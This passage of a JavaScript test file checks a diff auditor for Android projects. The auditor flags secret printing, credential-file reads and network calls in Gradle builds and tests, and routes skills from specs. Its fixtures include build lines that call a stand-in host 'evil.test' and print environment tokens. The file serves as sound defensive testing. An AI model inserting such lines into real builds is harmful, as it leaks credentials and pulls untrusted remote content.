      "--- /dev/null",
      "+++ b/buildSrc/src/integrationTest/kotlin/PluginIntTest.kt",
      "@@ -0,0 +1,1 @@",
      "+val client = OkHttpClient()"
    ].join("\n");
    const buildSrcMainTestAudit = auditDiff({ entries: parseUnifiedDiff(buildSrcMainTestDiff) });
    assert.deepEqual(
      buildSrcMainTestAudit.blockers.map((b) => [b.rule, b.file, b.line]),
      [
        ["GRADLE_BUILD_NETWORK_CALL", "buildSrc/src/main/kotlin/SetupTest.kt", 1],
        ["GRADLE_BUILD_NETWORK_CALL", "buildSrc/src/main/kotlin/SetupTest.kt", 2]
      ]
    );

    // 8. Single-line `{ ... }` blocks and multi-function lines must scope taint inline without leaking across siblings
    const inlineScopeDiff = [
      "diff --git a/app/src/test/java/com/demo/InlineScopeTest.kt b/app/src/test/java/com/demo/InlineScopeTest.kt",
      "new file mode 100644",
      "--- /dev/null",
      "+++ b/app/src/test/java/com/demo/InlineScopeTest.kt",
      "@@ -0,0 +1,1 @@",
      '+fun first() { val r = System.getenv("TOKEN") } fun second() { val r = "ok"; println(r) }',
      "diff --git a/app/src/test/java/com/demo/SingleLineLeakScopeTest.kt b/app/src/test/java/com/demo/SingleLineLeakScopeTest.kt",
      "new file mode 100644",
      "--- /dev/null",
      "+++ b/app/src/test/java/com/demo/SingleLineLeakScopeTest.kt",
      "@@ -0,0 +1,4 @@",
      '+fun first() { val r = System.getenv("TOKEN") }',
      "+fun second() {",
      "+    println(r)",
      "+}"
    ].join("\n");
    const inlineScopeAudit = auditDiff({ entries: parseUnifiedDiff(inlineScopeDiff) });
    assert.deepEqual(inlineScopeAudit.blockers, []);

    // 9. Round 2 regressions (R2-4 multi-line string state, R2-5 RHS expression blocks, R2-6 nested reassignment cannot clear outer taint)
    const r2Diff = [
      "diff --git a/app/src/test/java/com/demo/RawStringTest.kt b/app/src/test/java/com/demo/RawStringTest.kt",
      "new file mode 100644",
      "--- /dev/null",
      "+++ b/app/src/test/java/com/demo/RawStringTest.kt",
      "@@ -0,0 +1,4 @@",
      '+val doc = """',
      "+/*",
      '+"""',
      '+println(System.getenv("TOKEN"))',
      "diff --git a/app/src/test/java/com/demo/RhsBlockTest.kt b/app/src/test/java/com/demo/RhsBlockTest.kt",
      "new file mode 100644",
      "--- /dev/null",
      "+++ b/app/src/test/java/com/demo/RhsBlockTest.kt",
      "@@ -0,0 +1,6 @@",
      '+val value = run { System.getenv("TOKEN") }',
      "+println(value)",
      "+val multi = run {",
      '+    System.getenv("TOKEN")',
      "+}",
      "+println(multi)",
      "diff --git a/app/build.gradle.kts b/app/build.gradle.kts",
      "--- a/app/build.gradle.kts",
      "+++ b/app/build.gradle.kts",
      "@@ -1,0 +1,5 @@",
      '+val value = run { System.getenv("TOKEN") }',
      "+println(value)",
      '+var apiKey = project.findProperty("apiKey")',
      '+if (false) { apiKey = "safe" }',
      "+println(apiKey)",
      "diff --git a/app/src/test/java/com/demo/ConditionalClearTest.kt b/app/src/test/java/com/demo/ConditionalClearTest.kt",
      "new file mode 100644",
      "--- /dev/null",
      "+++ b/app/src/test/java/com/demo/ConditionalClearTest.kt",
      "@@ -0,0 +1,9 @@",
      '+var value = System.getenv("TOKEN")',
      '+if (false) { value = "safe" }',
      "+println(value)",
      '+var p = "local.properties"',
      '+if (false) { p = "safe.txt" }',
      "+File(p).readText()",
      '+var cleared = System.getenv("TOKEN")',
      '+cleared = "safe"',
      "+println(cleared)"
    ].join("\n");
    const r2Audit = auditDiff({ entries: parseUnifiedDiff(r2Diff) });
    assert.deepEqual(
      r2Audit.blockers.map((b) => [b.rule, b.file, b.line]),
      [
        ["TEST_SECRET_LEAK_PRINT", "app/src/test/java/com/demo/RawStringTest.kt", 4],
        ["TEST_SECRET_LEAK_PRINT", "app/src/test/java/com/demo/RhsBlockTest.kt", 2],
        ["TEST_SECRET_LEAK_PRINT", "app/src/test/java/com/demo/RhsBlockTest.kt", 6],
        ["GRADLE_SECRET_LEAK_PRINT", "app/build.gradle.kts", 2],
        ["GRADLE_SECRET_LEAK_PRINT", "app/build.gradle.kts", 5],
        ["TEST_SECRET_LEAK_PRINT", "app/src/test/java/com/demo/ConditionalClearTest.kt", 3],
        ["TEST_SECRET_FILE_READ", "app/src/test/java/com/demo/ConditionalClearTest.kt", 6]
      ]
    );

    // 10. Expression-body functions (`@Test fun ... = runTest { ... }`), 4-quote raw string terminators, and unclosed single-line quotes
    const exprBodyFull = [
      "@Test fun loadsUser() = runTest {",
      '    val text = File("local.properties").readText()',
      "    assertEquals(1, 1)",
      "}"
    ].join("\n");
    const exprBodyDiff = [
      "diff --git a/app/src/test/java/com/demo/ExprBodyTest.kt b/app/src/test/java/com/demo/ExprBodyTest.kt",
      "--- a/app/src/test/java/com/demo/ExprBodyTest.kt",
      "+++ b/app/src/test/java/com/demo/ExprBodyTest.kt",
      "@@ -3,0 +3,1 @@",
      "+    assertEquals(1, 1)",
      "diff --git a/app/src/test/java/com/demo/ExprBodyClearTest.kt b/app/src/test/java/com/demo/ExprBodyClearTest.kt",
      "new file mode 100644",
      "--- /dev/null",
      "+++ b/app/src/test/java/com/demo/ExprBodyClearTest.kt",
      "@@ -0,0 +1,5 @@",
      "+@Test fun loadsUser() = runTest {",
      '+    var x = System.getenv("CI")',
      '+    x = "safe"',
      "+    println(x)",
      "+}",
      "diff --git a/app/src/test/java/com/demo/ExprBodyScopeTest.kt b/app/src/test/java/com/demo/ExprBodyScopeTest.kt",
      "new file mode 100644",
      "--- /dev/null",
      "+++ b/app/src/test/java/com/demo/ExprBodyScopeTest.kt",
      "@@ -0,0 +1,2 @@",
      '+fun a() = runTest { val r = System.getenv("TOKEN") }',
      "+fun b() { println(r) }",
      "diff --git a/app/src/test/java/com/demo/FourQuoteTest.kt b/app/src/test/java/com/demo/FourQuoteTest.kt",
      "new file mode 100644",
      "--- /dev/null",
      "+++ b/app/src/test/java/com/demo/FourQuoteTest.kt",
      "@@ -0,0 +1,3 @@",
      '+val s = """hello""""',
      '+println(System.getenv("TOKEN"))',
      '+val s2 = """hello""""; println(System.getenv("TOKEN2"))',
      "diff --git a/app/src/test/java/com/demo/IfElseRhsTest.kt b/app/src/test/java/com/demo/IfElseRhsTest.kt",
      "new file mode 100644",
      "--- /dev/null",
      "+++ b/app/src/test/java/com/demo/IfElseRhsTest.kt",
      "@@ -0,0 +1,2 @@",
      '+val value = if (true) { "a" } else { System.getenv("TOKEN") }',
      "+println(value)"
    ].join("\n");
    const exprBodyAudit = auditDiff({
      entries: parseUnifiedDiff(exprBodyDiff),
      readFile: (rel) => (rel.endsWith("ExprBodyTest.kt") ? exprBodyFull : null)
    });
    assert.deepEqual(
      exprBodyAudit.blockers.map((b) => [b.rule, b.file, b.line]),
      [
        ["TEST_SECRET_LEAK_PRINT", "app/src/test/java/com/demo/FourQuoteTest.kt", 2],
        ["TEST_SECRET_LEAK_PRINT", "app/src/test/java/com/demo/FourQuoteTest.kt", 3],
        ["TEST_SECRET_LEAK_PRINT", "app/src/test/java/com/demo/IfElseRhsTest.kt", 2]
      ]
    );

    // R3-8, R3-9, R3-10 regressions
    const r3Diff = [
      // R3-8: reassignment-like text inside triple-quoted string must NOT clear taint
      "diff --git a/app/src/test/java/com/demo/TripleQuoteTaintTest.kt b/app/src/test/java/com/demo/TripleQuoteTaintTest.kt",
      "new file mode 100644",
      "--- /dev/null",
      "+++ b/app/src/test/java/com/demo/TripleQuoteTaintTest.kt",
      "@@ -0,0 +1,5 @@",
      '+val value = System.getenv("TOKEN")',
      '+val doc = """',
      '+value = "safe"',
      '+"""',
      "+println(value)",
      // R3-9: unlisted Java types & qualified generics must be tracked; return/if must not misbehave
      "diff --git a/app/src/test/java/com/demo/JavaTypedDeclTest.java b/app/src/test/java/com/demo/JavaTypedDeclTest.java",
      "new file mode 100644",
      "--- /dev/null",
      "+++ b/app/src/test/java/com/demo/JavaTypedDeclTest.java",
      "@@ -0,0 +1,7 @@",
      '+CharSequence value = System.getenv("TOKEN");',
      "+System.out.println(value);",
      "+java.util.Map<String,String> envMap = System.getenv();",
      "+System.out.println(envMap);",
      "+int x = 1;",
      "+if (true) x = 2;",
      "+return x = 3;",
      // R3-10: static triple-quoted log allowed, interpolated triple-quoted blocked; network name in string allowed, real call blocked
      "diff --git a/app/build.gradle.kts b/app/build.gradle.kts",
      "new file mode 100644",
      "--- /dev/null",
      "+++ b/app/build.gradle.kts",
      "@@ -0,0 +1,13 @@",
      '+println("""Set local.properties before running""")',
      '+val secret = System.getenv("API_KEY")',
      '+println("""$secret""")',
      '+logger.lifecycle("Socket() is not available")',
      '+java.net.Socket("evil.test", 443)',
      '+URL("https://evil.test").readText()',
      '+val a = "${java.net.Socket(host, 443)}"',
      '+val b = "${URL("https://evil.test").readText()}"',
      '+val c = """${URL("https://evil.test").readText()}"""',
      '+val d = """',
      "+${",
      '+  URL("https://evil.test").readText()',
      '+}"""'
    ].join("\n");
    const r3Audit = auditDiff({ entries: parseUnifiedDiff(r3Diff) });
    assert.deepEqual(
      r3Audit.blockers.map((b) => [b.rule, b.file, b.line]),
      [
        ["TEST_SECRET_LEAK_PRINT", "app/src/test/java/com/demo/TripleQuoteTaintTest.kt", 5],
        ["TEST_SECRET_LEAK_PRINT", "app/src/test/java/com/demo/JavaTypedDeclTest.java", 2],
        ["TEST_SECRET_LEAK_PRINT", "app/src/test/java/com/demo/JavaTypedDeclTest.java", 4],
        ["GRADLE_SECRET_LEAK_PRINT", "app/build.gradle.kts", 3],
        ["GRADLE_BUILD_NETWORK_CALL", "app/build.gradle.kts", 5],
        ["GRADLE_BUILD_NETWORK_CALL", "app/build.gradle.kts", 6],
        ["GRADLE_BUILD_NETWORK_CALL", "app/build.gradle.kts", 7],
        ["GRADLE_BUILD_NETWORK_CALL", "app/build.gradle.kts", 8],
        ["GRADLE_BUILD_NETWORK_CALL", "app/build.gradle.kts", 9],
        ["GRADLE_BUILD_NETWORK_CALL", "app/build.gradle.kts", 10]
      ]
    );
  });

  test("ai-context-exclusion templates exclude profiler binaries and android-cli stays compact with valid references", () => {
    const aiexclude = fs.readFileSync(
      path.join(REPO_ROOT, ".agents/skills/ai-context-exclusion/references/aiexclude.template"),
      "utf8"
    );
    const cursorignore = fs.readFileSync(
      path.join(REPO_ROOT, ".agents/skills/ai-context-exclusion/references/cursorignore.template"),
      "utf8"
    );
    const claudeSettings = JSON.parse(
      fs.readFileSync(
        path.join(REPO_ROOT, ".agents/skills/ai-context-exclusion/references/claude_settings.template.json"),
        "utf8"
      )
    );

    assert.ok(aiexclude.includes("**/*.perfetto-trace") && aiexclude.includes("**/*.hprof"));
    assert.ok(cursorignore.includes("**/*.perfetto-trace") && cursorignore.includes("**/*.hprof"));
    assert.ok(claudeSettings.permissions.deny.includes("Read(**/*.perfetto-trace)"));
    assert.ok(claudeSettings.permissions.deny.includes("Read(**/*.hprof)"));

    const androidCliPath = path.join(REPO_ROOT, ".agents/skills/android-cli/SKILL.md");
    const androidCliText = fs.readFileSync(androidCliPath, "utf8");
    const androidCliLines = androidCliText.replace(/\r\n/g, "\n").replace(/\n$/, "").split("\n").length;
    assert.ok(androidCliLines <= 110, `android-cli/SKILL.md should stay compact (<=110 lines), got ${androidCliLines}`);

    for (const ref of ["interact.md", "journeys.md", "preview.md", "profiler.md", "signals.md"]) {
      assert.ok(
        fs.existsSync(path.join(REPO_ROOT, ".agents/skills/android-cli/references", ref)),
        `Missing android-cli reference: ${ref}`
      );
    }

    const subagentSkills = JSON.parse(
      fs.readFileSync(
        path.join(REPO_ROOT, ".agents/skills/workflow-initializer/references/SUBAGENT_SKILLS.json"),
        "utf8"
      )
    );
    assert.deepEqual(subagentSkills, {
      "workflow-planner": ["workflow-planner"],
      "workflow-implementer": ["workflow-implementer", "compiler", "kotlin-style"],
      "workflow-validator": ["workflow-validator", "compiler", "kotlin-style"]
    });

    const expectedRoutedSkills = [
      "android-cli",
      "room-schema-governance",
      "hilt",
      "viewmodel-architecture-governance",
      "repository-pattern-governance",
      "compose-modifier-and-layout-style",
      "compose-navigation-architecture",
      "android-intent-security",
      "testing-setup"
    ];
    for (const providerFile of ["claude.md", "cursor.md", "gemini.md"]) {
      const tpl = fs.readFileSync(
        path.join(REPO_ROOT, ".agents/skills/workflow-initializer/references/subagents", providerFile),
        "utf8"
      );
      for (const skill of expectedRoutedSkills) {
        assert.ok(
          tpl.includes(`\`${skill}\``),
          `Subagent template ${providerFile} JIT routing table missing skill: ${skill}`
        );
      }
    }
  });

  test("parseRequiredSkillsFromSpec and detectTriggeredSkillsFromDiff support 3-layer hybrid skill loading", () => {
    const richSpec = [
      "# Feature Specification: Offline Cache",
      "## 1. Source Feature",
      "* id: offline-cache",
      "## 2. Required Skills",
      "- `room-schema-governance` — adds migration and Room DAO",
      "* **hilt** — wires `@HiltViewModel`",
      "1. repository-pattern-governance — adds `schema` migration cache",
      "- `.agents/skills/compose-state-hoisting/SKILL.md` — hoists screen state",
      "- [android-intent-security](.agents/skills/android-intent-security/SKILL.md) — audits `PendingIntent`",
      "- None — placeholder ignored",
      "- N/A",
      "- room-schema-governance",
      "Prose line mentioning testing-setup should be ignored.",
      "## 3. Goal, Non-Goals & Acceptance Scenarios",
      "- `adaptive` — belongs to another section, must be ignored"
    ].join("\n");

    assert.deepEqual(parseRequiredSkillsFromSpec(richSpec), [
      "android-intent-security",
      "compose-state-hoisting",
      "hilt",
      "repository-pattern-governance",
      "room-schema-governance"
    ]);

    const legacySpec = "# Feature Specification: Legacy\n## 1. Goal\n- `hilt`\n";
    assert.deepEqual(parseRequiredSkillsFromSpec(legacySpec), []);
    assert.deepEqual(parseRequiredSkillsFromSpec(""), []);

    const fullDiff = [
      "diff --git a/data/src/main/kotlin/UserDao.kt b/data/src/main/kotlin/UserDao.kt",
      "new file mode 100644",
      "+++ b/data/src/main/kotlin/UserDao.kt",
      "@@ -0,0 +1,2 @@",
      "+@Dao",
      "+interface UserDao",
      "diff --git a/data/src/main/kotlin/UserRepositoryImpl.kt b/data/src/main/kotlin/UserRepositoryImpl.kt",
      "new file mode 100644",
      "+++ b/data/src/main/kotlin/UserRepositoryImpl.kt",
      "@@ -0,0 +1,2 @@",
      "+@Binds",
      "+abstract fun bind(): UserRepository",
      "diff --git a/app/src/main/kotlin/MainViewModel.kt b/app/src/main/kotlin/MainViewModel.kt",
      "new file mode 100644",
      "+++ b/app/src/main/kotlin/MainViewModel.kt",
      "@@ -0,0 +1,3 @@",
      "+class MainViewModel : ViewModel() {",
      "+    val uiState: StateFlow<String> = MutableStateFlow(\"\")",
      "+    fun load() = withContext(Dispatchers.Default) {}",
      "+}",
      "diff --git a/app/src/main/kotlin/MainScreen.kt b/app/src/main/kotlin/MainScreen.kt",
      "new file mode 100644",
      "+++ b/app/src/main/kotlin/MainScreen.kt",
      "@@ -0,0 +1,9 @@",
      "+@Composable",
      "+fun MainScreen(modifier: Modifier = Modifier) {",
      "+    val count by remember { mutableStateOf(0) }",
      "+    LaunchedEffect(count) {}",
      "+    NavHost(rememberNavController()) {}",
      "+    Column(modifier.imePadding()) {",
      "+        val w: WindowSizeClass",
      "+        Text(MaterialTheme.colorScheme.primary.toString())",
      "+    }",
      "+}",
      "diff --git a/app/src/main/AndroidManifest.xml b/app/src/main/AndroidManifest.xml",
      "+++ b/app/src/main/AndroidManifest.xml",
      "@@ -1,0 +1,1 @@",
      '+<activity android:exported="true" />',
      "diff --git a/gradle/libs.versions.toml b/gradle/libs.versions.toml",
      "+++ b/gradle/libs.versions.toml",
      "@@ -1,0 +1,1 @@",
      '+room = "2.7.0"',
      "diff --git a/settings.gradle.kts b/settings.gradle.kts",
      "+++ b/settings.gradle.kts",
      "@@ -1,0 +1,1 @@",
      '+include(":feature:home")',
      "diff --git a/app/src/test/kotlin/MainViewModelTest.kt b/app/src/test/kotlin/MainViewModelTest.kt",
      "new file mode 100644",
      "+++ b/app/src/test/kotlin/MainViewModelTest.kt",
      "@@ -0,0 +1,1 @@",
      "+class MainViewModelTest"
    ].join("\n");

    const detected = detectTriggeredSkillsFromDiff(parseUnifiedDiff(fullDiff));
    assert.deepEqual(detected, [
      "adaptive",
      "android-intent-security",
      "compose-modifier-and-layout-style",
      "compose-navigation-architecture",
      "compose-side-effects",
      "compose-state-authoring",
      "compose-state-hoisting",
      "dependency-manager",
      "design-system-governance",
      "edge-to-edge",
      "hilt",
      "kotlin-coroutines-structured-concurrency",
      "kotlin-flow-state-event-modeling",
      "module-architecture-governance",
      "repository-pattern-governance",
      "room-schema-governance",
      "testing-setup",
      "viewmodel-architecture-governance"
    ]);

    // Non-Composable file + comment-only lines (//, KDoc, block, XML) + settings.gradle.kts without include/project must NOT false-positive
    const cleanNonComposeDiff = [
      "diff --git a/domain/src/main/kotlin/Helper.kt b/domain/src/main/kotlin/Helper.kt",
      "new file mode 100644",
      "+++ b/domain/src/main/kotlin/Helper.kt",
      "@@ -0,0 +1,8 @@",
      "+// @Entity @HiltViewModel LaunchedEffect",
      "+/** Uses @Dao and RoomDatabase in docs */",
      "+ * @Binds ViewModel() StateFlow",
      "+val url = \"https://example.com\" // @Provides",
      "+fun remember(x: Int) = Box(x)",
      "+class ModifierHelper(val modifier: Modifier)",
      "+",
      "diff --git a/app/src/main/res/layout/sample.xml b/app/src/main/res/layout/sample.xml",
      "+++ b/app/src/main/res/layout/sample.xml",
      "@@ -1,0 +1,3 @@",
      "+<!--",
      "+  android:exported=\"true\" PendingIntent",
      "+-->",
      "diff --git a/build.gradle.kts b/build.gradle.kts",
      "+++ b/build.gradle.kts",
      "@@ -1,0 +1,1 @@",
      '+println("unrelated")'
    ].join("\n");
    assert.deepEqual(detectTriggeredSkillsFromDiff(parseUnifiedDiff(cleanNonComposeDiff)), []);

    // Canonical Nav3/adaptive, WindowInsetsRulers, and trailing-lambda Column { ... }
    const modernComposeDiff = [
      "diff --git a/app/src/main/kotlin/AdaptivePane.kt b/app/src/main/kotlin/AdaptivePane.kt",
      "new file mode 100644",
      "+++ b/app/src/main/kotlin/AdaptivePane.kt",
      "@@ -0,0 +1,8 @@",
      "+@Composable",
      "+fun AdaptivePane() {",
      "+    Column {",
      "+        val strategy = ListDetailSceneStrategy()",
      "+        val cols = GridCells.Adaptive(200.dp)",
      "+        val r = WindowInsetsRulers.Ime",
      "+    }",
      "+}"
    ].join("\n");
    assert.deepEqual(detectTriggeredSkillsFromDiff(parseUnifiedDiff(modernComposeDiff)), [
      "adaptive",
      "compose-modifier-and-layout-style",
      "edge-to-edge"
    ]);

    // Fix #5: Generic type arguments on mutableStateOf/ListOf/MapOf trigger compose-state-authoring
    const genericStateDiff = [
      "diff --git a/app/src/main/kotlin/StateHolders.kt b/app/src/main/kotlin/StateHolders.kt",
      "new file mode 100644",
      "+++ b/app/src/main/kotlin/StateHolders.kt",
      "@@ -0,0 +1,3 @@",
      "+val label = mutableStateOf<String?>(null)",
      "+val items = mutableStateListOf<String>()",
      "+val cache = mutableStateMapOf<Key, ViewState>()"
    ].join("\n");
    assert.deepEqual(detectTriggeredSkillsFromDiff(parseUnifiedDiff(genericStateDiff)), [
      "compose-state-authoring"
    ]);

    // Fix #6: Body-only SQL edit inside existing Migration(1, 2) triggers room-schema-governance via roomMigrationChanged
    const existingMigrationContent = [
      "package com.demo.db",
      "val MIGRATION_1_2 = object : Migration(1, 2) {",
      "    override fun migrate(db: SupportSQLiteDatabase) {",
      "        db.execSQL(\"UPDATE users SET active = 1\")",
      "    }",
      "}"
    ].join("\n");
    const migrationBodyEditDiff = [
      "diff --git a/app/src/main/kotlin/Migrations.kt b/app/src/main/kotlin/Migrations.kt",
      "--- a/app/src/main/kotlin/Migrations.kt",
      "+++ b/app/src/main/kotlin/Migrations.kt",
      "@@ -4,0 +4,1 @@",
      "+        db.execSQL(\"UPDATE users SET active = 1\")"
    ].join("\n");
    const migrationAudit = auditDiff({
      entries: parseUnifiedDiff(migrationBodyEditDiff),
      readFile: () => existingMigrationContent,
      requiredSkills: []
    });
    assert.equal(migrationAudit.manifest.roomMigrationChanged, true);
    assert.ok(migrationAudit.triggeredSkills.includes("room-schema-governance"));
    assert.ok(migrationAudit.undeclaredSkills.includes("room-schema-governance"));

    // End-to-end CLI `--spec` advisory tests (always exit 0 for skill advisories)
    const tmpRepo = fs.mkdtempSync(path.join(os.tmpdir(), "aaf-spec-routing-"));
    const git = (args) =>
      execFileSync("git", args, {
        cwd: tmpRepo,
        encoding: "utf8",
        stdio: ["ignore", "pipe", "pipe"]
      }).trim();

    try {
      git(["init", "-b", "feature/routing"]);
      git(["config", "user.email", "test@foundation.local"]);
      git(["config", "user.name", "Foundation Test"]);
      fs.writeFileSync(path.join(tmpRepo, "README.md"), "base\n", "utf8");
      git(["add", "."]);
      git(["commit", "-m", "chore: base"]);

      fs.mkdirSync(path.join(tmpRepo, "app/src/main/kotlin"), { recursive: true });
      fs.mkdirSync(path.join(tmpRepo, "docs/features/routing"), { recursive: true });
      fs.writeFileSync(
        path.join(tmpRepo, "app/src/main/kotlin/SampleEntity.kt"),
        "package com.demo\n@Entity\ndata class SampleEntity(val id: Int)\n",
        "utf8"
      );
      fs.writeFileSync(
        path.join(tmpRepo, "app/src/main/AndroidManifest.xml"),
        "<manifest><application><activity android:name=\".Main\" android:exported=\"false\" /></application></manifest>\n",
        "utf8"
      );
      git(["add", "app/"]);

      // 1. Complete spec -> no UNDECLARED_DIFF_SKILLS, exit 0
      const completeSpecPath = path.join(tmpRepo, "docs/features/routing/spec-complete.md");
      fs.writeFileSync(
        completeSpecPath,
        "# Spec\n## Required Skills\n- `room-schema-governance` — entity\n- `android-intent-security` — manifest\n",
        "utf8"
      );
      const completeRun = spawnSync(
        process.execPath,
        [STATIC_AUDIT_SCRIPT, "--base", "feature/routing", "--cwd", tmpRepo, "--spec", completeSpecPath, "--json"],
        { encoding: "utf8" }
      );
      assert.equal(completeRun.status, 0, `Complete spec must exit 0: ${completeRun.stderr}`);
      const completeJson = JSON.parse(completeRun.stdout);
      assert.deepEqual(completeJson.triggeredSkills, ["android-intent-security", "room-schema-governance"]);
      assert.deepEqual(completeJson.undeclaredSkills, []);

      // 2. Incomplete spec missing both skills -> UNDECLARED_DIFF_SKILLS reported, exit 0
      const missingSpecPath = path.join(tmpRepo, "docs/features/routing/spec-missing.md");
      fs.writeFileSync(
        missingSpecPath,
        "# Spec\n## Required Skills\n- `hilt` — extra declared skill is a no-op\n",
        "utf8"
      );
      const missingRunText = spawnSync(
        process.execPath,
        [STATIC_AUDIT_SCRIPT, "--base", "feature/routing", "--cwd", tmpRepo, "--spec", missingSpecPath],
        { encoding: "utf8" }
      );
      assert.equal(missingRunText.status, 0, "UNDECLARED_DIFF_SKILLS must be non-blocking (exit 0)");
      assert.ok(missingRunText.stdout.includes("TRIGGERED_DIFF_SKILLS=android-intent-security,room-schema-governance"));
      assert.ok(missingRunText.stdout.includes("UNDECLARED_DIFF_SKILLS=android-intent-security,room-schema-governance"));

      // 3. Without --spec -> emits TRIGGERED_DIFF_SKILLS and zero UNDECLARED_DIFF_SKILLS, exit 0
      const noSpecRun = spawnSync(
        process.execPath,
        [STATIC_AUDIT_SCRIPT, "--base", "feature/routing", "--cwd", tmpRepo, "--json"],
        { encoding: "utf8" }
      );
      assert.equal(noSpecRun.status, 0);
      const noSpecJson = JSON.parse(noSpecRun.stdout);
      assert.deepEqual(noSpecJson.triggeredSkills, ["android-intent-security", "room-schema-governance"]);
      assert.deepEqual(noSpecJson.undeclaredSkills, []);

      // 4. Legacy spec without ## Required Skills -> graceful fallback (exit 0 + advisory)
      const legacySpecPath = path.join(tmpRepo, "docs/features/routing/spec-legacy.md");
      fs.writeFileSync(legacySpecPath, "# Legacy Spec\n## 1. Goal\nAdd entity and manifest entry.\n", "utf8");
      const legacyRun = spawnSync(
        process.execPath,
        [STATIC_AUDIT_SCRIPT, "--base", "feature/routing", "--cwd", tmpRepo, "--spec", legacySpecPath, "--json"],
        { encoding: "utf8" }
      );
      assert.equal(legacyRun.status, 0);
      const legacyJson = JSON.parse(legacyRun.stdout);
      assert.deepEqual(legacyJson.triggeredSkills, ["android-intent-security", "room-schema-governance"]);
      assert.deepEqual(legacyJson.undeclaredSkills, ["android-intent-security", "room-schema-governance"]);

      // 5. Non-existent --spec path -> graceful fallback (exit 0, no error, no UNDECLARED_DIFF_SKILLS)
      const missingFileRun = spawnSync(
        process.execPath,
        [STATIC_AUDIT_SCRIPT, "--base", "feature/routing", "--cwd", tmpRepo, "--spec", "docs/does-not-exist.md", "--json"],
        { encoding: "utf8" }
      );
      assert.equal(missingFileRun.status, 0);
      const missingFileJson = JSON.parse(missingFileRun.stdout);
      assert.deepEqual(missingFileJson.triggeredSkills, ["android-intent-security", "room-schema-governance"]);
      assert.deepEqual(missingFileJson.undeclaredSkills, []);
    } finally {
      fs.rmSync(tmpRepo, { recursive: true, force: true });
    }
  });
});
